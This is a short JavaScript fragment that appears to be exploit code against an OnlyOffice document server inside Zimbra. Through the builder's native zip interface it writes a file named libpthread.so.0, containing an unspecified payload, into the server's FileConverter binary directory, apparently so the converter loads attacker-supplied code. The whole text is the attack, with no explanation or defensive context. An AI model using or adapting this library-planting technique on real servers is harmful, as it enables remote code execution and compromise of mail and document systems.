var files = CreateNativeZip();
files.open("/opt/zimbra/onlyoffice/documentserver/server/FileConverter/bin");
files.addFile("libpthread.so.0", payload);
builderJS.SaveFile("docx", "result.docx", "");
